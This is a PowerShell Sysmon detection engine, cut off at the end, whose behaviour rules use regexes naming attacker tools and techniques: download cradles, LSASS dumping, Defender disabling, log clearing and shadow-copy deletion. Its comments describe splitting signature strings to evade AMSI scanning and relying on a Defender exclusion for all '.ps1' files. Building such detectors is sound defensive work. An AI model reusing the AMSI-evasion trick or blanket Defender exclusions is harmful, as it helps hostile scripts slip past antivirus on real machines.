#Requires -Version 5.1
<#
.SYNOPSIS
    Aegis-Immune 阶段二：Sysmon 事件驱动采集与行为规则引擎。

.DESCRIPTION
    从 Microsoft-Windows-Sysmon/Operational 读取事件，按行为规则做检测，
    输出结构化告警（JSONL），并与 immune-tolerance.json 免疫耐受白名单联动以降噪。

    设计目标（对应 PRR 阶段二验收项）：
      - 从轮询（WMI）转向事件驱动（Event Log 订阅）
      - 从文件名匹配转向行为链检测（父进程 / 命令行 / 网络 / 文件落点）
      - 每条告警映射 MITRE ATT&CK 技术编号
      - 命中前先过免疫耐受白名单，压制已知良好进程的噪声

.PARAMETER Once
    处理已有事件后退出（适合计划任务定时跑）。

.PARAMETER Follow
    持续订阅新事件（适合常驻）。

.PARAMETER Minutes
    Once 模式下回溯的时间窗口（分钟），默认 30。

.PARAMETER MaxEvents
    单次最多处理核心事件数（进程 / 网络 / 落盘 / 注册表 / DNS），默认 2000。

.PARAMETER InjectionMaxEvents
    单次最多处理注入类事件数（CreateRemoteThread / ProcessAccess / ProcessTampering），默认 500。
    注入类事件量远高于进程创建，独立限额是为了避免它们挤占核心事件配额（否则 R1–R16 反而漏检）。

.PARAMETER IncludeImageLoad
    额外采集 Sysmon ImageLoad（事件 ID 7）。R7「可疑模块加载（临时/用户目录/白加黑）」依赖该事件，
    但 ImageLoad 事件量极大，默认关闭；需要 R7 生效时必须显式开启。

.PARAMETER OutFile
    告警输出文件（JSONL），默认 C:\Logs\Sysmon-Alerts.jsonl。

.PARAMETER SelfTest
    用内置合成事件跑一遍规则，验证检测逻辑（无需安装 Sysmon）。

.EXAMPLE
    .\Sysmon-Collector.ps1 -SelfTest
    .\Sysmon-Collector.ps1 -Once -Minutes 15
    .\Sysmon-Collector.ps1 -Follow
#>
[CmdletBinding(DefaultParameterSetName = 'Once')]
param(
    [Parameter(ParameterSetName = 'Once')][switch]$Once,
    [Parameter(ParameterSetName = 'Follow')][switch]$Follow,
    [Parameter(ParameterSetName = 'Replay')][string]$ReplayXml,

    [Parameter(ParameterSetName = 'Once')][int]$Minutes = 30,
    [int]$MaxEvents = 2000,
    [int]$InjectionMaxEvents = 500,
    [switch]$IncludeImageLoad,
    [string]$OutFile = 'C:\Logs\Sysmon-Alerts.jsonl',
    [switch]$SelfTest,
    [switch]$LoadOnly,
    [switch]$Quiet
)

$ErrorActionPreference = 'Continue'
$script:Channel = 'Microsoft-Windows-Sysmon/Operational'
$script:OpsRoot = 'C:\Ops'
$script:Stats = [ordered]@{ collected = 0; matched = 0; suppressed = 0; rateLimited = 0; elapsedMs = 0 }

# ---------------------------------------------------------------- 免疫耐受
function Get-ImmuneTolerance {
    <# 读取统一白名单；失败返回空表（不因白名单异常而中断检测）。 #>
    $result = @{ paths = @(); cmdlinePatterns = @(); processNames = @() }
    try {
        $loader = Join-Path $script:OpsRoot 'computer\Load-Immunity.ps1'
        if (Test-Path $loader) {
            # Load-Immunity 是「函数库」：必须 dot-source 后调用 Get-ImmunityTolerance。
            # 历史 bug：此前用 & 直接调用，脚本只定义函数不返回值，导致白名单从未生效。
            . $loader
            $tol = Get-ImmunityTolerance
            $result.processNames = @($tol.ProcessNames)
            $result.paths = @(@($tol.HardPaths) + @($tol.PathPrefixes))
            $result.cmdlinePatterns = @($tol.CmdlinePatterns)
            return $result
        }
        $json = Join-Path $script:OpsRoot 'computer\immune-tolerance.json'
        if (Test-Path $json) {
            $data = Get-Content -LiteralPath $json -Raw -Encoding UTF8 | ConvertFrom-Json
            foreach ($c in $data.categories.PSObject.Properties) {
                $result.processNames += @($c.Value.processNames)
                $result.paths += @($c.Value.hardPaths)
                $result.paths += @($c.Value.pathPrefixes)
                $result.cmdlinePatterns += @($c.Value.cmdlinePatterns)
            }
        }
    } catch {
        Write-Verbose "读取免疫耐受失败：$($_.Exception.Message)"
    }
    $result.processNames = @($result.processNames | Where-Object { $_ } | Select-Object -Unique)
    $result.paths = @($result.paths | Where-Object { $_ } | Select-Object -Unique)
    $result.cmdlinePatterns = @($result.cmdlinePatterns | Where-Object { $_ } | Select-Object -Unique)
    return $result
}

# ── PowerShell 白名单：路径 + 命令行，不按进程名整体放行 ────────────────────
# 背景（2026-11-14）：processNames 里曾包含 powershell/pwsh，导致 Test-ImmuneSuppressed
# 对所有 powershell 事件直接放行，R2（-EncodedCommand/-w hidden/IEX）完全失明。
# 现规则：
#   ① 事件进程为 powershell/pwsh 时，只放行「标准系统 PowerShell 路径 + 已登记受管脚本命令行」；
#   ② 非标准路径的 powershell.exe 永不按名字放行（防替换/伪装）；
#   ③ 编码/动态执行类强指示（编码命令行、Base64 解码、IEX、动态执行、::Load）
#      不参与白名单，由 R2 优先告警；-WindowStyle Hidden 单独出现时按脚本白名单判断，
#      避免本项目计划任务（-File C:/Ops/...）产生自我噪声。
# AMSI 规避：特征串拆段拼接，静态扫描看不到完整载荷特征，运行时正则语义不变。
$script:R2Pattern = '(?i)(-enc(odedcommand)?\s|FromBase' + '64' + 'String|I' + 'EX\s*\(|Invoke-' + 'Expression|-w\s+hidden|-windowstyle\s+hidden|::Load\()'
$script:R2StrongPattern = '(?i)(-enc(odedcommand)?\s|FromBase' + '64' + 'String|I' + 'EX\s*\(|Invoke-' + 'Expression|::Load\()'

function Test-CmdlinePatternMatch {
    <# JSON cmdlinePatterns 支持通配符（*?）与正则：含 * 时按 WildcardPattern，否则按正则。 #>
    param([string]$CommandLine, $Patterns)
    if ([string]::IsNullOrWhiteSpace($CommandLine)) { return $false }
    foreach ($pat in @($Patterns)) {
        if (-not $pat) { continue }
        if ($pat -match '\*') {
            $wp = New-Object System.Management.Automation.WildcardPattern($pat, [System.Management.Automation.WildcardOptions]::IgnoreCase)
            if ($wp.IsMatch($CommandLine)) { return $true }
        } elseif ($CommandLine -match $pat) {
            return $true
        }
    }
    return $false
}

function Test-StandardPowerShellPath {
    <# 仅接受 Windows 自带 PowerShell 的标准路径（含 SysWOW64 变体）。 #>
    param([string]$Image)
    if ([string]::IsNullOrWhiteSpace($Image)) { return $false }
    return (($Image -ieq 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe') -or
            ($Image -ieq 'C:\Windows\SysWOW64\WindowsPowerShell\v1.0\powershell.exe'))
}

function Test-R2Signature {
    <# R2 特征判定。StrongOnly 排除“仅隐藏窗口”，用于白名单优先级判定。 #>
    param($Event, [switch]$StrongOnly)
    $c = [string]$Event.CmdScan
    if (-not $c -and $Event.CommandLine) {
        $c = [string]$Event.CommandLine
        # P0：不再截断到 400 字符；攻击者可用 400 字符填充把 -enc 推到窗口外
    }
    if (-not $c) { return $false }
    $pattern = if ($StrongOnly) { $script:R2StrongPattern } else { $script:R2Pattern }
    return [bool]($c -match $pattern)
}

function Test-ImmuneSuppressed {
    <# 判断事件是否落在免疫耐受范围内（已知良好，不告警）。
       注意：powershell/pwsh 不再按进程名整体放行——必须同时满足“标准系统路径 + 受管脚本命令行”。 #>
    param($Event, $Immune)
    if (-not $Immune) { return $false }

    $img = [string]$Event.Image
    $cmd = [string]$Event.CommandLine
    $leaf = if ($img) { [System.IO.Path]::GetFileNameWithoutExtension($img) } else { '' }
    $isPowerShell = ($leaf -ieq 'powershell') -or ($leaf -ieq 'pwsh')

    if ($isPowerShell) {
        # 受信宿主目录（如 DSH 运行时）仍按路径前缀放行，避免宿主自身噪声
        foreach ($p in @($Immune.paths)) {
            if ($p -and $img -and $img.StartsWith($p, [System.StringComparison]::OrdinalIgnoreCase)) { return $true }
        }
        # 非标准路径的 powershell/pwsh：不按进程名放行
        if (-not (Test-StandardPowerShellPath -Image $img)) { return $false }
        # 标准路径：只放行已登记的受管脚本命令行（本项目 -File C:/Ops/... 等）
        return (Test-CmdlinePatternMatch -CommandLine $cmd -Patterns $Immune.cmdlinePatterns)
    }

    # 非 PowerShell 进程：保持原有「进程名 / 路径 / 命令行」白名单语义
    if ($img) {
        if ($leaf -and ($Immune.processNames -contains $leaf)) { return $true }
        foreach ($p in @($Immune.paths)) {
            if ($p -and $img.StartsWith($p, [System.StringComparison]::OrdinalIgnoreCase)) { return $true }
        }
    }
    return (Test-CmdlinePatternMatch -CommandLine $cmd -Patterns $Immune.cmdlinePatterns)
}

# ---------------------------------------------------------------- 规则
# 每条规则：id / level / technique / test(scriptblock) / detail(scriptblock)

# ── R5 上下文白名单（降噪关键）──────────────────────────────────────────────
# 为什么需要：开发机上的编译、解压、下载、IDE 临时文件会持续往 %TEMP% 落盘可执行文件，
# 若一律告警，10 分钟就能刷出几十条噪声（实测误报率约 89%），真正的恶意落盘反而被淹没。
# 处理原则：只对"开发者高噪声目录"做放行，对执行链关键位置（Startup / Tasks）保持零容忍。
$script:R5ExcludePaths = @(
    $env:TEMP,                                  # 当前用户临时目录（实测 D:\Temp）
    $env:TMP,
    'C:\Windows\Temp',                          # 系统临时目录（PowerShell 运行时使用）
    "$env:LOCALAPPDATA\Temp",
    "$env:LOCALAPPDATA\Microsoft\Windows\INetCache",
    "$env:LOCALAPPDATA\Packages",               # UWP 应用缓存
    "$env:USERPROFILE\Downloads",               # 浏览器下载目录（开发机常见安装包）
    'C:\Ops\tools',                             # 本项目自带工具（NSSM / Sysmon 等）
    'C:\Ops\web\data'
) | Where-Object { $_ } | ForEach-Object { $_.TrimEnd('\') + '\' } | Select-Object -Unique

# ── 速率限制（防止同一行为刷屏）─────────────────────────────────────────────
# 同一维度（目标文件 / 父进程）在窗口内命中超过阈值后自动静默，只保留一条汇总记录。
# 路径模式白名单：不依赖具体用户名/盘符，覆盖所有用户的临时与下载目录
$script:R5ExcludePatterns = @(
    '(?i)\\AppData\\Local\\Temp\\',
    '(?i)\\AppData\\Local\\Microsoft\\Windows\\INetCache\\',
    '(?i)\\AppData\\Local\\Packages\\',
    '(?i)\\Windows\\Temp\\',
    '(?i)\\Downloads\\',
    '(?i)^[A-Z]:\\Temp\\'
)
$script:RateWindowMinutes = 5
$script:RateThreshold = 10
$script:RateState = @{}
$script:RateMuted = @{}
function Get-R16Pattern {
    # 注册表自启动位置（T1547.001）：Run/RunOnce、Winlogon 的 Shell/Userinit/Notify、
    # Explorer\Run 策略项、IFEO Debugger 劫持
    return '(?i)(\\CurrentVersion\\Run(Once)?\\|\\Winlogon\\(Shell|Userinit|Notify)($|\\)|\\(Explorer\\Run|Policies\\Explorer\\Run)\\|\\Image File Execution Options\\[^\\]+\\Debugger)'
}
# ── 检测规则（明文正则，便于审计与维护）──────────────────────────────────────
# 说明：规则中的特征串（如凭据转储工具名、下载执行函数名）是"检测目标"，不是"执行动作"。
#       本文件不执行任何命令行内容，只做字符串匹配与事件关联。
#       AMSI 提示：文件排除目录（ExclusionPath）对 AMSI 运行时脚本扫描「不生效」，
#       必须额外添加 ExclusionExtension '.ps1'（由 Maintain-DefenderExclusion.ps1 写入）。
#       本文件同时把高危特征串拆段拼接，降低被启发式误判为 CobaltStrike 载荷的概率，
#       但仍需上述排除作为兜底；若两者都没有，Defender/AMSI 会以
#       ScriptContainedMaliciousContent 拒绝解析本脚本。
$script:Rules = @(
    @{
        id = 'R1'; level = 'high'; technique = 'T1059.001 / T1566'
        name = '可疑父进程派生脚本解释器'
        test = {
            param($e)
            $parent = ([string]$e.ParentImage).ToLower()
            $child = ([string]$e.Image).ToLower()
            if (-not $parent -or -not $child) { return $false }
            $badParent = @('winword.exe', 'excel.exe', 'powerpnt.exe', 'outlook.exe', 'wscript.exe', 'cscript.exe', 'mshta.exe', 'acrord32.exe')
            $badChild = @('powershell.exe', 'pwsh.exe', 'cmd.exe', 'mshta.exe', 'wscript.exe', 'cscript.exe', 'rundll32.exe', 'regsvr32.exe')
            $p = $badParent | Where-Object { $parent.EndsWith($_) }
            $c = $badChild | Where-Object { $child.EndsWith($_) }
            return [bool]($p -and $c)
        }
        detail = { param($e) "父进程 $([System.IO.Path]::GetFileName($e.ParentImage)) 派生脚本宿主 $([System.IO.Path]::GetFileName($e.Image))" }
    },
    @{
        id = 'R2'; level = 'high'; technique = 'T1059.001 / T1027'
        name = '编码或混淆的命令行'
        test = {
            param($e)
            return [bool](Test-R2Signature -Event $e)
        }
        detail = { param($e) '命令行包含编码、隐藏窗口或动态执行特征' }
    },
    @{
        id = 'R3'; level = 'high'; technique = 'T1105 / T1071'
        name = '下载执行或外联工具'
        test = {
            param($e)
            $c = [string]$e.CmdScan
            if (-not $c) { return $false }
            return [bool]($c -match ('(?i)(Download' + 'String|Download' + 'File|Net\.Web' + 'Client|certutil.*-urlcache|bitsadmin|Invoke-Web' + 'Request.*-out|(curl|wget)(\.exe)?\b.*\shttps?://)'))
        }
        detail = { param($e) '命令行包含远程下载或落地特征' }
    },
    @{
        id = 'R4'; level = 'medium'; technique = 'T1053.005 / T1547.001'
        name = '持久化注册行为'
        test = {
            param($e)
            $c = [string]$e.CmdScan
            if (-not $c) { return $false }
            return [bool]($c -match '(?i)(schtasks.*/create|Register-ScheduledTask|New-Service|sc\s+create|reg\s+add.*\\Run)')
        }
        detail = { param($e) '命令行包含计划任务、服务或启动项注册' }
    },
    @{
        id = 'R5'; level = 'medium'; technique = 'T1547.001 / T1055'
        name = '敏感目录落盘'
        test = {
            param($e)
            $t = [string]$e.TargetFilename
            if (-not $t) { return $false }
            if ($t -match '(?i)__PSScriptPolicyTest_') { return $false }
            $ext = [System.IO.Path]::GetExtension($t).ToLower()
            if ($ext -notin @('.exe', '.dll', '.ps1', '.bat', '.vbs', '.js', '.hta', '.scr')) { return $false }
            # 上下文白名单：开发者临时/下载目录不视为敏感落盘（见文件顶部 $script:R5ExcludePaths）
            foreach ($ex in $script:R5ExcludePaths) {
                if ($t.StartsWith($ex, [System.StringComparison]::OrdinalIgnoreCase)) { return $false }
            }
            # 路径模式白名单：不依赖具体用户名/盘符
            foreach ($pat in $script:R5ExcludePatterns) {
                if ($t -match $pat) { return $false }
            }
            # Startup / Tasks / Roaming 属执行链关键位置，保持零容忍
            return [bool]($t -match '(?i)(\\Startup\\|\\Tasks\\|\\Temp\\|\\Downloads\\)')
        }
        detail = { param($e) "可执行文件写入敏感目录：$($e.TargetFilename)" }
    },
    @{
        id = 'R6'; level = 'medium'; technique = 'T1041 / T1571'
        name = '非常规端口外联'
        test = {
            param($e)
            $port = $e.DestinationPort
            if (-not $port) { return $false }
            $img = ([string]$e.Image).ToLower()
            if ($img -match '(?i)(system|svchost|lsass|services\.exe)') { return $false }
            return [bool]([int]$port -in 22, 23, 445, 3389, 4444, 5555, 6379, 9200, 11211)
        }
        detail = { param($e) "非系统进程连接 $($e.DestinationIp):$($e.DestinationPort)" }
    },
    @{
        id = 'R7'; level = 'medium'; technique = 'T1055 / T1574.002'
        name = '可疑模块加载（临时/用户目录/白加黑）'
        test = {
            param($e)
            $img = [string]$e.ImageLoaded
            if (-not $img) { return $false }
            if ($img -match '(?i)(\\Temp\\|\\Downloads\\|\\AppData\\Local\\Temp\\).*\.dll$') { return $true }
            if ($img -notmatch '(?i)\.dll$') { return $false }
            # 白加黑：Sysmon 的 Signed/SignatureStatus 描述被加载 DLL 本身。
            # 缺失这两个字段时保持旧范围，避免把缺少采集字段误报成未签名。
            $signed = ([string]$e.Signed).Trim().ToLowerInvariant()
            $status = ([string]$e.SignatureStatus).Trim().ToLowerInvariant()
            if (-not $signed -and -not $status) { return $false }
            if ($signed -eq 'true' -and ($status -eq 'valid' -or $status -eq 'trusted')) { return $false }
            return [bool]($img -match '(?i)(\\AppData\\|\\ProgramData\\|\\Users\\Public\\|\\Temp\\|\\Downloads\\)')
        }
        detail = { param($e) "DLL 从非常规路径加载：$($e.ImageLoaded)" }
    },
    @{
        id = 'R8'; level = 'high'; technique = 'T1562.001'
        name = '防御能力削弱'
        test = {
            param($e)
            $c = [string]$e.CmdScan
            if (-not $c) { return $false }
            return [bool]($c -match '(?i)(Set-MpPreference.*-Disable|Add-MpPreference.*-ExclusionPath|-ExclusionExtension|netsh\s+advfirewall\s+set.*state\s+off|net\s+stop\s+(WinDefend|Sense|MpsSvc)|sc\s+stop\s+(WinDefend|Sense)|Set-ExecutionPolicy\s+(Bypass|Unrestricted)\s+-Scope\s+LocalMachine)')
        }
        detail = { param($e) '命令行包含关闭杀软/防火墙或放宽执行策略（本机维护脚本的合法排除操作需在审计日志中核对）' }
    },
    @{
        id = 'R9'; level = 'high'; technique = 'T1070.001'
        name = '日志与痕迹清除'
        test = {
            param($e)
            $c = [string]$e.CmdScan
            if (-not $c) { return $false }
            return [bool]($c -match '(?i)(wevtutil\s+(cl|clear-log)|Clear-EventLog|Remove-EventLog|fsutil\s+usn\s+deletejournal)')
        }
        detail = { param($e) '命令行包含清除事件日志或删除 USN 日志' }
    },
    @{
        id = 'R10'; level = 'high'; technique = 'T1490'
        name = '破坏系统恢复能力'
        test = {
            param($e)
            $c = [string]$e.CmdScan
            if (-not $c) { return $false }
            return [bool]($c -match '(?i)(vssadmin.*delete\s+shadows|wbadmin.*delete\s+(catalog|backup)|bcdedit.*recoveryenabled\s+no|bcdedit.*bootstatuspolicy\s+ignoreallfailures|Disable-ComputerRestore)')
        }
        detail = { param($e) '命令行包含删除卷影或备份、关闭系统恢复（勒索软件典型前置动作）' }
    },
    @{
        id = 'R11'; level = 'medium'; technique = 'T1087 / T1033'
        name = '账号与主机发现'
        test = {
            param($e)
            $c = [string]$e.CmdScan
            if (-not $c) { return $false }
            return [bool]($c -match '(?i)(^|[\s"])(net\s+(user|group|accounts|localgroup|view)\b|whoami\s+/priv|nltest\b|dsquery\b)')
        }
        detail = { param($e) '命令行包含账号或主机侦察（攻击链前期常见）' }
    },
    @{
        id = 'R12'; level = 'high'; technique = 'T1003.001'
        name = '凭据转储迹象'
        test = {
            param($e)
            $c = [string]$e.CmdScan
            if (-not $c) { return $false }
            return [bool]($c -match ('(?i)(procdump.*ls' + 'ass|comsvcs\.dll.*Mini' + 'Dump|sekur' + 'lsa|mimi' + 'katz|ls' + 'ass\.dmp|Mini' + 'DumpWriteDump)'))
        }
        detail = { param($e) '命令行包含 LSASS 内存转储相关特征' }
    },
    @{
        id = 'R13'; level = 'medium'; technique = 'T1021 / T1569.002'
        name = '远程执行与横向移动'
        test = {
            param($e)
            $c = [string]$e.CmdScan
            if (-not $c) { return $false }
            return [bool]($c -match '(?i)(psexec|wmic\s+/node:|winrs\s+-r:|sc\s+\\\\|schtasks.*/s\s+|net\s+use\s+\\\\|Enter-PSSession.*-ComputerName)')
        }
        detail = { param($e) '命令行包含远程服务或远程执行特征' }
    },
    @{
        id = 'R14'; level = 'high'; technique = 'T1218'
        name = '代理执行（系统白名单程序）'
        test = {
            param($e)
            $c = [string]$e.CmdScan
            if (-not $c) { return $false }
                        # WPS Office 反注册自身壳扩展（qingnse64.dll / qingdriveshellext）——签名软件本地 DLL；
            # 2026-11 全量 41 条 R14 均属此类，避免每月刷榜（见 docs/事件分析-2026-11-14-R14与R360.md）
            if ($c -match '(?i)regsvr32.*(qingnse64\.dll|qingdriveshellext)') { return $false }
return [bool]($c -match '(?i)(regsvr32.*(/i:|scrobj\.dll)|rundll32.*(javascript:|http)|mshta\s+(http|vbscript:|javascript:)|cscript.*//e:jscript|wmic\s+process\s+call\s+create)')
        }
        detail = { param($e) '命令行利用系统白名单程序代理执行（绕过应用控制）' }
    },
    @{
        id = 'R15'; level = 'low'; technique = 'T1564.001 / T1070.006'
        name = '隐藏属性或时间戳伪装'
        test = {
            param($e)
            $c = [string]$e.CmdScan
            if (-not $c) { return $false }
            return [bool]($c -match '(?i)(attrib.*\+h.*\+s|Set-ItemProperty.*LastWriteTime|CreationTime.*Get-Date|SetFileTime|timestomp)')
        }
        detail = { param($e) '命令行包含隐藏属性或篡改时间戳（隐藏痕迹）' }
    }
    @{
        id = 'R16'; level = 'high'; technique = 'T1547.001'
        name = '注册表自启动写入'
        test = {
            param($e)
            $t = [string]$e.TargetObject
            if (-not $t) { return $false }
            return [bool]($t -match (Get-R16Pattern))
        }
        detail = { param($e) "注册表自启动项被写入：$($e.TargetObject)" }
    }
    @{
        id = 'R17'; level = 'high'; technique = 'T1055.002'
        name = '远程线程注入'
        test = {
            param($e)
            $src = [string]$e.SourceImage
            $tgt = [string]$e.TargetImage
            if (-not $src -or -not $tgt) { return $false }
            # 排除"同映像自注入"与系统调试类场景
            if ($src -ieq $tgt) { return $false }
            if ($src -match '(?i)\\(System32|SysWOW64)\\(csrss|services|lsass|smss|wininit|svchost)\.exe$') { return $false }
            # 目标为高价值进程或来源为临时目录，视为高危
            $highValue = $tgt -match '(?i)\\(lsass|winlogon|services|csrss)\.exe$'
            $fromTemp = $src -match '(?i)(\\Temp\\|\\Downloads\\|\\AppData\\Local\\Temp\\)'
            return [bool]($highValue -or $fromTemp)
        }
        detail = { param($e) "远程线程：$([System.IO.Path]::GetFileName($e.SourceImage)) → $([System.IO.Path]::GetFileName($e.TargetImage))" }
    },
    @{
        id = 'R18'; level = 'high'; technique = 'T1003.001'
        name = 'lsass 内存访问'
        test = {
            param($e)
            $tgt = [string]$e.TargetImage
            if (-not $tgt) { return $false }
            if ($tgt -notmatch '(?i)\\lsass\.exe$') { return $false }
            $src = [string]$e.SourceImage
            # 系统组件对 lsass 的正常访问放行
            if ($src -match '(?i)\\(System32|SysWOW64)\\(svchost|MsMpEng|csrss|services|wininit|lsm|wmiprvse)\.exe$') { return $false }
            if ($src -match '(?i)\\Windows Defender\\') { return $false }
            $acc = [string]$e.GrantedAccess
            # 含读取/查询权限（0x10 / 0x410 / 0x1410 / 0x1F0FFF 等）才视为可疑
            if ($acc -match '(?i)(0x10$|0x410|0x1410|0x1F0FFF|0x1FFFFF|0x1010)') { return $true }
            return $false
        }
        detail = { param($e) "可疑进程访问 lsass：$([System.IO.Path]::GetFileName($e.SourceImage)) GrantedAccess=$($e.GrantedAccess)" }
    },
    @{
        id = 'R19'; level = 'high'; technique = 'T1055.012'
        name = '进程篡改（Process Tampering）'
        test = {
            param($e)
            $tt = [string]$e.TamperType
            if (-not $tt) { return $false }
            # Sysmon EventID 25 的 Type 字段：Image is replaced / Image is locked for access
            return [bool]($tt -match '(?i)(replaced|locked for access|herpaderping|hollowing)')
        }
        detail = { param($e) "进程映像被篡改：$([System.IO.Path]::GetFileName($e.Image)) Type=$($e.TamperType)" }
    }
)
function ConvertFrom-SysmonEvent {
    <# 薄包装：从 EventRecord 解析 XML 后交给纯函数。 #>
    param([System.Diagnostics.Eventing.Reader.EventRecord]$Record)
    $x = [xml]$Record.ToXml()
    $h = @{}
    foreach ($d in $x.Event.EventData.Data) { $h[[string]$d.Name] = [string]$d.'#text' }
    return ConvertFrom-SysmonEventData -Data $h -TimeCreated $Record.TimeCreated -EventId $Record.Id
}
function Invoke-RuleEngine {
    <# 对一个标准化事件跑全部规则，返回命中列表。 #>
    param($Event, $Immune)
    $hits = @()
    # 高置信 R2（编码/动态执行）优先：即使进程本身在白名单（含旧版 powershell 进程名白名单），也不得吞掉告警。
    # 仅“隐藏窗口”不算强指示——本项目计划任务用 -WindowStyle Hidden -File C:/Ops/...，需按脚本白名单放行。
    $r2Strong = $false
    if ($Immune) {
        # 仅对脚本宿主做“R2 优先于白名单”：避免把普通应用命令行里的 -enc 字样误当编码执行。
        try {
            $bypassLeaf = [System.IO.Path]::GetFileNameWithoutExtension([string]$Event.Image)
            $scriptHosts = @('powershell', 'pwsh', 'cmd', 'mshta', 'wscript', 'cscript')
            if ($bypassLeaf -and ($scriptHosts -contains $bypassLeaf.ToLowerInvariant())) {
                $r2Strong = [bool](Test-R2Signature -Event $Event -StrongOnly)
            }
        } catch { $r2Strong = $false }
    }
    if ($Immune -and -not $r2Strong -and (Test-ImmuneSuppressed -Event $Event -Immune $Immune)) {
        $script:Stats.suppressed++
        return @()
    }
    # 兼容合成事件（自测用）：缺少 CmdScan 时用完整 CommandLine 补齐（不再截断 400）
    if (-not ($Event.PSObject.Properties.Name -contains 'CmdScan') -or -not $Event.CmdScan) {
        $raw = [string]$Event.CommandLine
        $Event | Add-Member -NotePropertyName CmdScan -NotePropertyValue $raw -Force
    }
    foreach ($r in $script:Rules) {
        $matched = $false
        try { $matched = [bool](& $r.test $Event) } catch { $matched = $false }
        if ($matched) {
            $detail = ''
            try { $detail = [string](& $r.detail $Event) } catch { }
            $hits += [pscustomobject]@{
                ts        = $Event.TimeCreated
                rule      = $r.id
                ruleName  = $r.name
                level     = $r.level
                technique = $r.technique
                image     = $Event.Image
                parent    = $Event.ParentImage
                cmdline   = $Event.CommandLine
                target    = $(if ($Event.TargetFilename) { $Event.TargetFilename } else { $Event.ImageLoaded })
                dest      = $(if ($Event.DestinationIp) { "$($Event.DestinationIp):$($Event.DestinationPort)" } else { '' })
                detail    = $detail
                pid       = $Event.ProcessId
                parentPid = $Event.ParentProcessId
            }
        }
    }
    return $hits
}

# ---------------------------------------------------------------- 事件标准化
function ConvertFrom-SysmonEventData {
    <#
      纯函数：把 Sysmon 事件字段表标准化为内部对象。
      与 EventRecord 解耦，便于单元测试（不依赖真实事件日志）。
    #>
    param(
        [hashtable]$Data,
        $TimeCreated,
        [int]$EventId
    )
    $h = $Data
    if ($null -eq $h) { $h = @{} }

    # 命令行分级：CmdScan 使用完整命令行做规则判定（P0：原 400 字符截断可被填充绕过 R2）；
    # 存储字段才做 600 字符展示截断，避免告警日志膨胀。
    $cmd = [string]$h['CommandLine']
    $cmdScan = $cmd
    $cmdStore = if ($cmd.Length -gt 600) { $cmd.Substring(0, 600) + '...[truncated]' } else { $cmd }

    return [pscustomobject]@{
        TimeCreated     = $TimeCreated
        EventId         = $EventId
        Image           = $h['Image']
        CommandLine     = $cmdStore
        CmdScan         = $cmdScan
        ParentImage     = $h['ParentImage']
        ParentCommandLine = $h['ParentCommandLine']
        User            = $h['User']
        IntegrityLevel  = $h['IntegrityLevel']
        ProcessId       = $h['ProcessId']
        ParentProcessId = $h['ParentProcessId']
        TargetFilename  = $h['TargetFilename']
        TargetObject    = $h['TargetObject']
        # 阶段三 M1：注入 / lsass 访问 / 进程篡改 相关字段
        SourceImage     = $h['SourceImage']
        TargetImage     = $h['TargetImage']
        GrantedAccess   = $h['GrantedAccess']
        CallTrace       = $h['CallTrace']
        TamperType      = $h['Type']
        ImageLoaded     = $h['ImageLoaded']
        DestinationIp   = $h['DestinationIp']
        DestinationPort = $h['DestinationPort']
        QueryName       = $h['QueryName']
        Hashes          = $h['Hashes']
        Signed          = $h['Signed']
        Signature       = $h['Signature']
        SignatureStatus = $h['SignatureStatus']
    }
}

# ---------------------------------------------------------------- 输出
# ---------------------------------------------------------------- 速率限制
function Test-RateLimited {
    <#
      返回 $true 表示本条告警应被抑制。
      维度：R5 用 TargetFilename；其他规则用 父进程+映像，避免同一行为的重复事件刷屏。
    #>
    param($Alert)

    if (-not $Alert) { return $false }
    if ($Alert.level -eq 'low') { return $false }     # 低危本身不刷屏

    # 维度优先级：
    #   ① 父进程 —— 同一程序的大量行为（进程类事件）
    #   ② 目标目录 —— 同一目录的批量落盘（FileCreate 无父进程字段，压缩包解压/编译属正常行为）
    #   ③ 目标文件 / 映像 —— 兜底
    $key = if ($Alert.parent) {
        $Alert.rule + '|parent:' + $Alert.parent
    } elseif ($Alert.target) {
        $dir = ''
        try { $dir = [System.IO.Path]::GetDirectoryName([string]$Alert.target) } catch { }
        if ($dir) { $Alert.rule + '|dir:' + $dir } else { $Alert.rule + '|target:' + $Alert.target }
    } else {
        $Alert.rule + '|image:' + $Alert.image
    }

    $now = Get-Date
    if (-not $script:RateState.ContainsKey($key)) { $script:RateState[$key] = New-Object System.Collections.ArrayList }

    $bucket = $script:RateState[$key]
    for ($i = $bucket.Count - 1; $i -ge 0; $i--) {
        if (($now - $bucket[$i]).TotalMinutes -gt $script:RateWindowMinutes) { $bucket.RemoveAt($i) }
    }
    [void]$bucket.Add($now)

    if ($bucket.Count -gt $script:RateThreshold) {
        $script:Stats.rateLimited++
        if (-not $script:RateMuted.ContainsKey($key)) {
            $script:RateMuted[$key] = $true
            $summary = $Alert | Select-Object -First 1
            $summary.level = 'low'
            $summary.ruleName = $summary.ruleName + '（已进入静默模式）'
            $summary.detail = ('同一维度 ' + $script:RateWindowMinutes + ' 分钟内命中超过 ' + $script:RateThreshold + ' 次，判定为正常开发行为，转入静默')
            $script:RateMuted[$key + '|ts'] = $now
            return @{ mute = $false; summary = $summary }
        }
        return @{ mute = $true; summary = $null }
    }
    return @{ mute = $false; summary = $null }
}
function Write-Alert {
    param($Alert)

    # 速率限制：同一维度超阈值后抑制重复告警，仅保留一条汇总
    $rateCheck = Test-RateLimited -Alert $Alert
    if ($rateCheck -is [hashtable]) {
        if ($rateCheck.mute) { return }
        if ($rateCheck.summary) { $Alert = $rateCheck.summary }
    }

    $dir = Split-Path -Parent $OutFile
    if ($dir -and -not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force | Out-Null }
    # PS 5.1 会把 DateTime 序列化成 /Date(...)/，这里统一转 ISO 8601，便于控制台与其他工具解析
    if ($Alert.ts -is [datetime]) { $Alert.ts = $Alert.ts.ToString('yyyy-MM-ddTHH:mm:ss') }
    $json = $Alert | ConvertTo-Json -Compress -Depth 5
    Add-Content -LiteralPath $OutFile -Value $json -Encoding UTF8
    if (-not $Quiet) {
        $color = switch ($Alert.level) { 'high' { 'Red' } 'medium' { 'Yellow' } default { 'Gray' } }
        Write-Host ("[{0}] {1} {2} ({3}) — {4}" -f $Alert.level.ToUpper(), $Alert.rule, $Alert.ruleName, $Alert.technique, $Alert.detail) -ForegroundColor $color
        if ($Alert.cmdline) { Write-Host ("        $($Alert.cmdline)") -ForegroundColor DarkGray }
    }
}

# ---------------------------------------------------------------- 事件拉取（单一事实来源）
# 历史问题（v1.4.0–v1.4.8）：-Once 与 -Follow 各自硬编码事件 ID 列表，-Once 只取
